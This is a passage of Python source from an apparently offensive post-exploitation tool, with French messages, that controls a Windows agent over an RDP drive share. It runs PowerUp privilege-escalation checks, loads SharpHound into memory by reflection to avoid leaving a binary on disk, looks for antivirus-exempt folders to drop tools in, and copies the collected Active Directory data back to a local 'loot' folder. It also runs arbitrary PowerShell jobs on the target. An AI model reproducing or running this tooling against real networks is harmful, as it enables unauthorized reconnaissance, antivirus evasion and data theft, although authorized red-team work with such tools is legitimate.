    if log_name:
        _save_peas_loot(target, ensure_dirs(target)[1], log_name, ts, "", out)
    return rc

def run_powerup(target, args=None, out=None, creds=None):
    out = out or color.default_out
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    d, share = ensure_dirs(target)
    ts = time.strftime("%Y%m%d_%H%M%S")
    ok, rc = _run_powerup(client, share, out, ts, extra_args=args)
    if ok:
        out("\n[+] PowerUp (Invoke-AllChecks) exécuté avec succès (mémoire, sans binaire détecté sur disque).\n")
        return rc
    raise RuntimeError(
        "PowerUp indisponible ou sortie bloquée. Vérifiez que les modules PowerView/PowerUp gzip sont présents dans tools/modules/."
    )


def _run_bloodhound_mem(client, target, zpath, args, out):
    _stage_local(target, zpath, "tools/sharphound-mem.zip")
    from .transfer import win_temp_dir

    win_temp = win_temp_dir(client)
    d, share = ensure_dirs(target)
    ts = time.strftime("%Y%m%d_%H%M%S")
    uid = f"{ts}_{os.getpid()}_{uuid.uuid4().hex[:8]}"
    if args:
        attempts = [list(args)]
    else:
        attempts = [
            None,
            ["--collectionmethods", "All"],
            ["-c", "All"],
        ]
    last_log = ""
    for attempt_idx, extra_args in enumerate(attempts):
        auid = uid if attempt_idx == 0 else f"{uid}_{attempt_idx}"
        wrapper = f"bhm_{auid}.ps1"
        log_name = f"bhm_{auid}.log"
        done_name = f"bhm_{auid}.done"
        zip_name = f"bhm_{auid}.zip"
        work_name = f"airdp_bh_{auid}"
        win_work = win_temp + work_name
        if extra_args is None:
            arg_list = ["-c", "All", "--outputdirectory", win_work, "--zipfilename", f"airdp_{auid}.zip"]
        else:
            arg_list = list(extra_args)
            low_args = [str(x).lower() for x in arg_list]
            if "--outputdirectory" not in low_args and "-o" not in low_args:
                arg_list += ["--outputdirectory", win_work]
            if "--zipfilename" not in low_args and "--zipfile" not in low_args:
                arg_list += ["--zipfilename", f"airdp_{auid}.zip"]
        argv_literal = "@(" + ",".join(_ps_quote(str(a)) for a in arg_list) + ")"
        ps = (
            "$ErrorActionPreference = 'Continue'\n"
            f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
            f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
            f"$outzip = '\\\\tsclient\\airdp\\xfer\\{zip_name}'\n"
            f"$work = Join-Path $env:TEMP '{work_name}'\n"
            "if (Test-Path -LiteralPath $work) { Remove-Item -LiteralPath $work -Recurse -Force -ErrorAction SilentlyContinue }\n"
            "New-Item -ItemType Directory -Force -Path $work | Out-Null\n"
            "$sw = $null; $code = 1\n"
            "try {\n"
            "  Add-Type -AssemblyName System.IO.Compression.FileSystem\n"
            "  $zip = [IO.Compression.ZipFile]::OpenRead('\\\\tsclient\\airdp\\tools\\sharphound-mem.zip')\n"
            "  $entry = $zip.GetEntry('SharpHound.exe')\n"
            "  if (-not $entry) { throw 'SharpHound.exe absent de sharphound-mem.zip' }\n"
            "  $ms = New-Object IO.MemoryStream\n"
            "  $st = $entry.Open(); $st.CopyTo($ms); $st.Close(); $zip.Dispose()\n"
            "  $bytes = $ms.ToArray(); $ms.Close()\n"
            "  $asm = [Reflection.Assembly]::Load($bytes)\n"
            "  $bf = [Reflection.BindingFlags] 'Public,Static'\n"
            "  $loader = $asm.GetType('Costura.AssemblyLoader', $false)\n"
            "  if ($loader) { $loader.GetMethod('Attach', $bf).Invoke($null, @()) }\n"
            "  $prog = $asm.GetType('Sharphound.Program', $false)\n"
            "  if (-not $prog) { throw 'Sharphound.Program introuvable' }\n"
            "  $sw = New-Object IO.StreamWriter($log, $false)\n"
            "  $sw.AutoFlush = $true\n"
            "  [Console]::SetOut($sw); [Console]::SetError($sw)\n"
            f"  $argv = [string[]]{argv_literal}\n"
            "  $prog.GetMethod('InvokeSharpHound', $bf).Invoke($null, @(,$argv))\n"
            "  $sw.Flush(); $sw.Close(); $sw = $null\n"
            "  $z = Get-ChildItem -LiteralPath $work -Filter *.zip -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1\n"
            f"  if (-not $z) {{ $z = Get-ChildItem -LiteralPath $env:TEMP -Filter 'airdp_{auid}*.zip' -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1 }}\n"
            "  if ($z -and $z.Length -gt 0) {\n"
            "    Copy-Item -LiteralPath $z.FullName -Destination $outzip -Force -ErrorAction Stop\n"
            "    Add-Content -LiteralPath $log -Value ('[airdp] zip=' + $z.FullName) -Encoding utf8\n"
            "    try { Remove-Item -LiteralPath $work -Recurse -Force -ErrorAction SilentlyContinue } catch {}\n"
            "    $code = 0\n"
            "  } else {\n"
            "    Add-Content -LiteralPath $log -Value '[airdp] aucun zip produit' -Encoding utf8\n"
            "    $code = 2\n"
            "  }\n"
            "} catch {\n"
            "  try { if ($sw) { $sw.Flush(); $sw.Close() } } catch {}\n"
            "  try { [IO.File]::AppendAllText($log, (\"ERROR: \" + ($_ | Out-String))) } catch {}\n"
            "  $code = 1\n"
            "}\n"
            "try { Set-Content -LiteralPath $done -Value $code -Encoding ascii } catch {}\n"
        )
        _write_wrapper(share, wrapper, ps)
        for _n in (log_name, done_name, zip_name):
            try:
                (share / "xfer" / _n).unlink()
            except Exception:
                pass
        out(f"[*] Lancement de SharpHound en mémoire (tentative {attempt_idx + 1}/{len(attempts)})...\n")
        wpid = _start_wrapper(client, wrapper)
        rc = _stream_files(share, log_name, done_name, out)
        if not (share / "xfer" / done_name).exists() and wpid:
            try:
                client.exec(f"taskkill /PID {int(wpid)} /T /F", timeout=10.0)
            except Exception:
                pass
        try:
            lp = share / "xfer" / log_name
            last_log = lp.read_text(errors="replace") if lp.exists() else ""
        except Exception:
            last_log = ""
        zip_share = share / "xfer" / zip_name
        if zip_share.exists() and zip_share.stat().st_size > 0:
            loot = _loot_dir(target) / f"bloodhound_{auid}.zip"
            shutil.copy2(zip_share, loot)
            try:
                os.chmod(loot, 0o600)
            except Exception:
                pass
            out(f"[+] Archive BloodHound téléchargée (mémoire) : {loot} ({loot.stat().st_size} octets)\n")
            try:
                if (share / "xfer" / log_name).exists():
                    lootlog = _loot_dir(target) / f"bloodhound_{auid}.log"
                    shutil.copy2(share / "xfer" / log_name, lootlog)
                    try:
                        os.chmod(lootlog, 0o600)
                    except Exception:
                        pass
                    out(f"[+] Log SharpHound : {lootlog}\n")
            except Exception:
                pass
            return 0 if rc in (0, None) else rc
        out(f"[!] Tentative mémoire {attempt_idx + 1} sans archive .zip exploitable (rc={rc})\n")
        if last_log.strip():
            lines = last_log.strip().splitlines()
            out("[!] Dernières lignes du log SharpHound :\n" + "\n".join(lines[-15:]) + "\n")
        if attempt_idx < len(attempts) - 1:
            time.sleep(1.0)
    return None


def run_bloodhound(target, args=None, out=None, creds=None):
    out = out or color.default_out
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    mem_zip = ensure_sharphound_mem_zip()
    if mem_zip is not None:
        try:
            rc = _run_bloodhound_mem(client, target, mem_zip, args, out)
            if rc is not None:
                return rc
        except Exception as e:
            out(f"[!] Échec SharpHound en mémoire : {e}\n")
        out("[*] Repli sur l'exécution disque de SharpHound...\n")
    return _run_bloodhound_disk(target, args, out=out, creds=creds)


def _run_bloodhound_disk(target, args=None, out=None, creds=None):
    out = out or color.default_out
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    zpath = ensure_sharphound_zip()
    if zpath.stat().st_size < 1024:
        raise RuntimeError("tools/sharphound.zip est vide ou invalide")
    staged_zip = _stage_local(target, zpath, "tools/sharphound.zip")
    exempt = _av_exempt_dir(client)
    if exempt:
        out(f"[+] Répertoire exempté détecté : {exempt}\n")
        base_hint = exempt.rstrip("\\") + "\\airdp_sharphound"
    else:
        base_hint = None
    out("[*] Upload de SharpHound vers Windows...\n")
    from .transfer import upload_with_fallback, win_temp_dir

    win_temp = win_temp_dir(client)
    win_zip = win_temp + "sharphound.zip"
    upload_with_fallback(client, target, staged_zip, win_zip, creds=creds, out=out)
    base_expr = _ps_quote(base_hint) if base_hint else "Join-Path $env:TEMP 'airdp_sharphound'"
    extract_ps = (
        "$ErrorActionPreference = 'Stop'; "
        "$base = " + base_expr + "; "
        "$zip = " + _ps_quote(win_zip) + "; "
        "if (Test-Path -LiteralPath $base) { Remove-Item -LiteralPath $base -Recurse -Force -ErrorAction SilentlyContinue }; "
        "New-Item -ItemType Directory -Force -Path $base | Out-Null; "
        "try { Expand-Archive -LiteralPath $zip -DestinationPath $base -Force -ErrorAction Stop } "
        "catch { if (Test-Path -LiteralPath $base) { Remove-Item -LiteralPath $base -Recurse -Force -ErrorAction SilentlyContinue }; Add-Type -AssemblyName System.IO.Compression.FileSystem; [System.IO.Compression.ZipFile]::ExtractToDirectory($zip, $base) }; "
        "$exe = Join-Path $base 'SharpHound.exe'; "
        "if (-not (Test-Path -LiteralPath $exe)) { throw 'SharpHound.exe introuvable apres extraction' }; "
        "Get-ChildItem -LiteralPath $base | Select-Object -ExpandProperty Name; "
        "Write-Output ('AIRDP_BASE=' + $base)"
    )
    ex = client.exec(extract_ps, timeout=180.0)
    if not ex.get("ok") or int(ex.get("rc") or 0) != 0 or "AIRDP_BASE=" not in (ex.get("out") or ""):
        raise RuntimeError("SharpHound extraction failed: " + ((ex.get("err") or ex.get("out") or "").strip()[:1000]))
    win_base = base_hint
    for _line in (ex.get("out") or "").splitlines():
        if _line.strip().startswith("AIRDP_BASE="):
            win_base = _line.strip().split("=", 1)[1]
            break
    if not win_base:
        win_base = r"%TEMP%\airdp_sharphound"
    out(f"[+] SharpHound extrait dans {win_base}\n")
    ts = time.strftime("%Y%m%d_%H%M%S")
    uid = f"{ts}_{os.getpid()}_{uuid.uuid4().hex[:8]}"
    if args:
        attempts = [list(args)]
    else:
        attempts = [
            None,
            ["--collectionmethods", "All"],
            ["-c", "All"],
        ]
    d, share = ensure_dirs(target)
    last_rc = 1
    last_log = ""
    for attempt_idx, extra_args in enumerate(attempts):
        auid = uid if attempt_idx == 0 else f"{uid}_{attempt_idx}"
        wrapper = f"bh_{auid}.ps1"
        log_name = f"bh_{auid}.log"
        done_name = f"bh_{auid}.done"
        zip_name = f"bh_{auid}.zip"
        work_name = f"airdp_bh_{auid}"
        win_work = win_temp + work_name
        if extra_args is None:
            arg_list = ["-c", "All", "--outputdirectory", win_work, "--zipfilename", f"airdp_{auid}.zip"]
        else:
            arg_list = list(extra_args)
            low_args = [str(x).lower() for x in arg_list]
            if "--outputdirectory" not in low_args and "-o" not in low_args:
                arg_list += ["--outputdirectory", win_work]
            if "--zipfilename" not in low_args and "--zipfile" not in low_args:
                arg_list += ["--zipfilename", f"airdp_{auid}.zip"]
        argstr = _arg_string(arg_list)
        ps = (
            "$ErrorActionPreference = 'Continue'\n"
            f"$work = Join-Path $env:TEMP '{work_name}'\n"
            "if (Test-Path -LiteralPath $work) { Remove-Item -LiteralPath $work -Recurse -Force -ErrorAction SilentlyContinue }\n"
            "New-Item -ItemType Directory -Force -Path $work | Out-Null\n"
            "$base = " + _ps_quote(win_base) + "\n"
            "$exe = Join-Path $base 'SharpHound.exe'\n"
            "if (-not (Test-Path -LiteralPath $exe)) { $exe = (Get-ChildItem -LiteralPath $base -Recurse -Filter SharpHound.exe -ErrorAction SilentlyContinue | Select-Object -First 1).FullName }\n"
            "if (-not $exe -or -not (Test-Path -LiteralPath $exe)) { foreach ($c in @('C:\\AD\\Tools\\BloodHound-master\\Collectors\\SharpHound.exe','C:\\AD\\Tools\\BloodHound-win32-x64\\BloodHound-win32-x64\\resources\\app\\Collectors\\SharpHound.exe')) { if (Test-Path -LiteralPath $c) { $exe = $c; break } } }\n"
            "if (-not $exe -or -not (Test-Path -LiteralPath $exe)) { if (Test-Path -LiteralPath 'C:\\AD\\Tools') { $exe = (Get-ChildItem -LiteralPath 'C:\\AD\\Tools' -Recurse -Filter SharpHound.exe -ErrorAction SilentlyContinue | Select-Object -First 1).FullName } }\n"
            f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
            f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
            f"$outzip = '\\\\tsclient\\airdp\\xfer\\{zip_name}'\n"
            f"$argstr = {_ps_quote(argstr)}\n"
            "try {\n"
            "  if (-not $exe -or -not (Test-Path -LiteralPath $exe)) { throw 'SharpHound.exe absent (supprime par l AV ou extraction invalide)' }\n"
            "  Set-Location -LiteralPath $base\n"
            f"  $bat = Join-Path $env:TEMP 'airdp_bh_run_{auid}.bat'\n"
            "  $line = 'cd /d \"' + $base + '\" & \"' + $exe + '\" ' + $argstr + ' > \"' + $log + '\" 2>&1'\n"
            "  $content = \"@echo off`r`n\" + $line + \"`r`n exit /b %ERRORLEVEL%`r`n\"\n"
            "  Set-Content -LiteralPath $bat -Value $content -Encoding ascii\n"
            "  & cmd.exe /c $bat\n"
            "  $code = $LASTEXITCODE\n"
            "  $z = $null\n"
            "  if (Test-Path -LiteralPath $work) { $z = Get-ChildItem -LiteralPath $work -Filter *.zip -Recurse -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1 }\n"
            "  if (-not $z -and (Test-Path -LiteralPath $base)) { $z = Get-ChildItem -LiteralPath $base -Filter *.zip -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1 }\n"
            f"  if (-not $z) {{ $z = Get-ChildItem -LiteralPath $env:TEMP -Filter 'airdp_{auid}*.zip' -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1 }}\n"
            "  if ($z -and $z.Length -gt 0) { Copy-Item -LiteralPath $z.FullName -Destination $outzip -Force -ErrorAction Stop; Add-Content -LiteralPath $log -Value ('[airdp] zip=' + $z.FullName) -Encoding utf8 }\n"
            "  elseif ($z) { Add-Content -LiteralPath $log -Value ('[airdp] zip vide=' + $z.FullName) -Encoding utf8 }\n"
            "  else { Add-Content -LiteralPath $log -Value '[airdp] aucun zip produit' -Encoding utf8 }\n"
            "} catch {\n"
            "  $_ | Out-File -LiteralPath $log -Append -Encoding utf8\n"
            "  $code = 1\n"
            "}\n"
            "Set-Content -LiteralPath $done -Value $code -Encoding ascii\n"
        )
        _write_wrapper(share, wrapper, ps)
        out(f"[*] Lancement de SharpHound (tentative {attempt_idx + 1}/{len(attempts)})...\n")
        wpid = _start_wrapper(client, wrapper)
        rc = _stream_files(share, log_name, done_name, out)
        last_rc = rc
        if not (share / "xfer" / done_name).exists() and wpid:
            try:
                client.exec(f"taskkill /PID {int(wpid)} /T /F", timeout=10.0)
            except Exception:
                pass
        try:
            lp = share / "xfer" / log_name
            last_log = lp.read_text(errors="replace") if lp.exists() else ""
        except Exception:
            last_log = ""
        if _peas_blocked_text(last_log):
            out("[!] SharpHound semble bloqué par Windows Defender / l'AV.\n")
        zip_share = share / "xfer" / zip_name
        if zip_share.exists() and zip_share.stat().st_size > 0:
            loot = _loot_dir(target) / f"bloodhound_{auid}.zip"
            shutil.copy2(zip_share, loot)
            try:
                os.chmod(loot, 0o600)
            except Exception:
                pass
            out(f"[+] Archive BloodHound téléchargée : {loot} ({loot.stat().st_size} octets)\n")
            try:
                if (share / "xfer" / log_name).exists():
                    lootlog = _loot_dir(target) / f"bloodhound_{auid}.log"
                    shutil.copy2(share / "xfer" / log_name, lootlog)
                    try:
                        os.chmod(lootlog, 0o600)
                    except Exception:
                        pass
                    out(f"[+] Log SharpHound : {lootlog}\n")
            except Exception:
                pass
            return 0 if rc in (0, None) else rc
        out(f"[!] Tentative {attempt_idx + 1} sans archive .zip exploitable (rc={rc})\n")
        if last_log.strip():
            lines = last_log.strip().splitlines()
            out("[!] Dernières lignes du log SharpHound :\n" + "\n".join(lines[-15:]) + "\n")
        if "SharpHound.exe absent" in last_log:
            out("[!] Exécutable SharpHound introuvable sur la cible (supprimé par l'AV ou chemin bloqué).\n")
            break
        if attempt_idx < len(attempts) - 1:
            time.sleep(1.0)
    out("[!] Aucune archive .zip produite par SharpHound après plusieurs tentatives (voir le log).\n")
    return last_rc or 1

def start_bg_job(target, command, out=None):
    out = out or color.default_out
    client = AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    d, share = ensure_dirs(target)
    jid = f"job_{time.strftime('%Y%m%d_%H%M%S')}_{os.getpid()}_{uuid.uuid4().hex[:8]}"
    wrapper = f"{jid}.ps1"
    log_name = f"{jid}.log"
    done_name = f"{jid}.done"
    ps = (
        "$ErrorActionPreference = 'Continue'\n"
        f"$cmd = {_ps_quote(command)}\n"
        f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'\n"
        f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'\n"
        "try {\n"
        "  try { $m = Join-Path $env:TEMP 'airdp\\modules'; if (Test-Path -LiteralPath $m) { Get-ChildItem -LiteralPath $m -Filter *.ps1 -ErrorAction SilentlyContinue | ForEach-Object { try { . $_.FullName *> $null } catch {} } } } catch {}\n"
        "  Set-Location -LiteralPath $env:USERPROFILE\n"
        "  $sb = [ScriptBlock]::Create($cmd)\n"
        "  & $sb *>&1 | Out-File -LiteralPath $log -Encoding utf8\n"
        "  if ($null -ne $LASTEXITCODE) { $code = $LASTEXITCODE } else { $code = 0 }\n"
        "} catch {\n"
        "  $_ | Out-File -LiteralPath $log -Append -Encoding utf8\n"
        "  $code = 1\n"
        "}\n"
        "Set-Content -LiteralPath $done -Value $code -Encoding ascii\n"
    )
    _write_wrapper(share, wrapper, ps)
    pid = _start_wrapper(client, wrapper)
    meta = {
        "id": jid,
        "target": target,
        "command": command,
        "wrapper": wrapper,
        "log": log_name,
        "done": done_name,
        "pid": pid,
        "started": time.time(),
    }
    jd = session_dir(target) / "jobs"
    jd.mkdir(parents=True, exist_ok=True)
    from .util import write_json_atomic
    write_json_atomic(jd / f"{jid}.json", meta)
    out(f"[+] job lancé : {jid} (pid={pid})\n")
    return meta


def list_bg_jobs(target):
    jd = session_dir(target) / "jobs"
    out = []
    if not jd.is_dir():
        return out
    from .util import read_json
    d, share = ensure_dirs(target)
    for f in sorted(jd.glob("*.json")):
        meta = read_json(f, {}) or {}
        if not meta:
            continue
        done = share / "xfer" / meta.get("done", "")
        rc = None
        if done.exists():
            try:
                rc = int(done.read_text(errors="replace").strip().splitlines()[0])
            except Exception:
                rc = 0
        meta["status"] = "done" if done.exists() else "running"
        meta["rc"] = rc
        out.append(meta)
    return out


def attach_bg_job(target, jid, out=None):
    out = out or color.default_out
    d, share = ensure_dirs(target)
    meta = None
    for m in list_bg_jobs(target):
        if m.get("id") == jid:
            meta = m
            break
    if not meta:
        raise RuntimeError("job inconnu: " + jid)
    if meta["status"] == "done":
        logp = share / "xfer" / meta["log"]
        if logp.exists():
            out(logp.read_text(errors="replace"))
        return meta.get("rc", 0)
    rc = _stream_files(share, meta["log"], meta["done"], out)
    return rc


def kill_bg_job(target, jid):
    client = AgentClient(target)
    meta = None
    for m in list_bg_jobs(target):
        if m.get("id") == jid:
            meta = m
            break
    if not meta:
        raise RuntimeError("job inconnu: " + jid)
    pid = meta.get("pid")
    if not pid:
        raise RuntimeError(f"job {jid}: PID inconnu, impossible de tuer le processus")
    client.exec(f"taskkill /PID {int(pid)} /T /F", timeout=15.0)
    d, share = ensure_dirs(target)
    try:
        (share / "xfer" / meta["done"]).write_text("-1", encoding="utf-8")
    except Exception:
        pass
    return True
